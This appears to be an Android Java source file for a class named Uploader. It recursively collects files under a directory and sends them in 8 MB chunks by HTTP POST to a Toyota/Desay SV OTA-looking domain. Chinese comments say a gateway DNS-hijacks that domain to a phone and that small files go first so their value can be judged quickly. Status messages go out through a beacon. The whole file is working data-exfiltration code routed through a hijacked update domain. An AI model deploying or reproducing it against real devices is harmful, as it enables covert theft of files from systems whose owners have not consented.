package com.avalon.helper;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.provider.OpenableColumns;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;

/**
 * 文件回传：每片 8MB POST 到 http://toyota23mm-ota.desaysv-iov.com/__upload/<名字>.p<i>
 * 网关原样落盘 /data/local/tmp/upload/<名字>.p<i>（该域名被网关 DNS 劫持到手机）。
 */
public class Uploader implements Runnable {
    static final String BASE = "http://toyota23mm-ota.desaysv-iov.com/__upload/";
    static final int CHUNK = 8 << 20;
    private final Context ctx;
    private final ArrayList<String[]> pairs;
    private final ArrayList<Uri> uris;
    private final Sink sink;

    private Uploader(Context ctx, ArrayList<String[]> pairs, ArrayList<Uri> uris, Sink sink) {
        this.ctx = ctx; this.pairs = pairs; this.uris = uris; this.sink = sink;
    }

    public static void files(Context ctx, ArrayList<String> paths, Sink sink) {
        ArrayList<String[]> pairs = new ArrayList<>();
        for (String p : paths) pairs.add(new String[]{p, null});
        new Thread(new Uploader(ctx, pairs, null, sink)).start();
    }

    /** 递归收集目录下所有文件，按大小升序（小文件先到，便于快速判断价值） */
    public static ArrayList<String[]> collectTree(String root) {
        ArrayList<String[]> out = new ArrayList<>();
        java.util.ArrayDeque<File> q = new java.util.ArrayDeque<>();
        q.add(new File(root));
        while (!q.isEmpty()) {
            File d = q.poll();
            File[] fs = d.listFiles();
            if (fs == null) continue;
            for (File f : fs) {
                if (f.isDirectory()) q.add(f);
                else if (f.isFile()) {
                    String rel = f.getAbsolutePath().substring(root.length()).replace('/', '_');
                    out.add(new String[]{f.getAbsolutePath(), rel});
                }
            }
        }
        // 按大小升序（插入排序；避免泛型 Comparator 的桥接方法触发 d8 崩溃）
        for (int i = 1; i < out.size(); i++) {
            String[] cur = out.get(i); long len = new File(cur[0]).length(); int j = i - 1;
            while (j >= 0 && new File(out.get(j)[0]).length() > len) { out.set(j + 1, out.get(j)); j--; }
            out.set(j + 1, cur);
        }
        return out;
    }

    /** (path, label) 对：label 用作上传文件名（避免不同目录同名冲突） */
    public static void pairs(Context ctx, ArrayList<String[]> pairs, Sink sink) {
        new Thread(new Uploader(ctx, pairs, null, sink)).start();
    }

    public static void uris(Context ctx, ArrayList<Uri> uris, Sink sink) {
        new Thread(new Uploader(ctx, null, uris, sink)).start();
    }

    private void log(String s) { sink.log(s); }

    @Override public void run() {
        if (pairs != null) {
            for (String[] pr : pairs) {
                String p = pr[0];
                String label = pr[1] != null ? pr[1] : new File(p).getName();
                try (InputStream in = new FileInputStream(p)) {
                    send(label, new File(p).length(), in);
                } catch (Exception e) { log("读失败 " + p + ": " + e); Beacon.send("upload fail " + p + " " + e); }
            }
        }
        if (uris != null) {
            for (Uri u : uris) {
                String name = name(u);
                try {
                    InputStream in = ctx.getContentResolver().openInputStream(u);
                    if (in == null) { log("打不开 " + u); continue; }
                    try { send(name, size(u), in); } finally { in.close(); }
                } catch (Exception e) { log("读失败 " + u + ": " + e); Beacon.send("upload fail " + name + " " + e); }
            }
        }
        log("上传结束");
    }

    private String name(Uri u) {
        Cursor c = null;
        try {
            c = ctx.getContentResolver().query(u, null, null, null, null);
            if (c != null && c.moveToFirst()) {
                int i = c.getColumnIndex(OpenableColumns.DISPLAY_NAME);
                if (i >= 0) { String s = c.getString(i); if (s != null) return s; }
            }
        } catch (Exception ignore) {
        } finally { if (c != null) c.close(); }
        String s = u.getLastPathSegment();
        return s == null ? "file.bin" : s;
    }

    private long size(Uri u) {
        Cursor c = null;
        try {
            c = ctx.getContentResolver().query(u, null, null, null, null);
            if (c != null && c.moveToFirst()) {
                int i = c.getColumnIndex(OpenableColumns.SIZE);
                if (i >= 0 && !c.isNull(i)) return c.getLong(i);
            }
        } catch (Exception ignore) {
        } finally { if (c != null) c.close(); }
        return -1;
    }

    private static String sanitize(String s) {
        StringBuilder b = new StringBuilder();
        for (char ch : s.toCharArray()) {
            boolean ok = (ch >= 'A' && ch <= 'Z') || (ch >= 'a' && ch <= 'z') || (ch >= '0' && ch <= '9') || ch == '.' || ch == '_' || ch == '-';
            b.append(ok ? ch : '_');
        }
        String out = b.toString();
        return out.length() == 0 ? "file.bin" : out.substring(0, Math.min(80, out.length()));
    }

    private void send(String rawName, long declared, InputStream in) throws Exception {
        String base = sanitize(rawName);
        byte[] buf = new byte[CHUNK];
        int idx = 0; long total = 0; long t0 = System.currentTimeMillis();
        while (true) {
            int n = 0;
            while (n < buf.length) {
                int r = in.read(buf, n, buf.length - n);
                if (r < 0) break;
                n += r;
            }
            if (n == 0) break;
            boolean last = (n < buf.length);
            String url = BASE + base + ".p" + idx;
            int code;
            try { code = post(url, buf, n); }
            catch (Exception e) {
                log("片 " + idx + " 失败，重试一次: " + e);
                Thread.sleep(1500);
                code = post(url, buf, n);
            }
            idx++; total += n;
            log("片 " + idx + ": " + n + " B → HTTP " + code + "  累计 " + total + " B" + (declared > 0 ? " / " + declared : ""));
            if (code != 204) { log("网关应答异常，终止 " + base); Beacon.send("upload abort " + base + " code=" + code); return; }
            if (last) break;
        }
        log("完成 " + base + "：" + idx + " 片 " + total + " 字节，" + (System.currentTimeMillis() - t0) / 1000 + " s");
        Beacon.send("upload done " + base + " parts=" + idx + " bytes=" + total);
    }

    private int post(String url, byte[] b, int n) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setRequestMethod("POST");
        c.setDoOutput(true);
        c.setFixedLengthStreamingMode(n);
        c.setConnectTimeout(5000);
        c.setReadTimeout(60000);
        c.setRequestProperty("Content-Type", "application/octet-stream");
        OutputStream os = c.getOutputStream();
        os.write(b, 0, n);
        os.flush();
        os.close();
        int code = c.getResponseCode();
        c.disconnect();
        return code;
    }
}
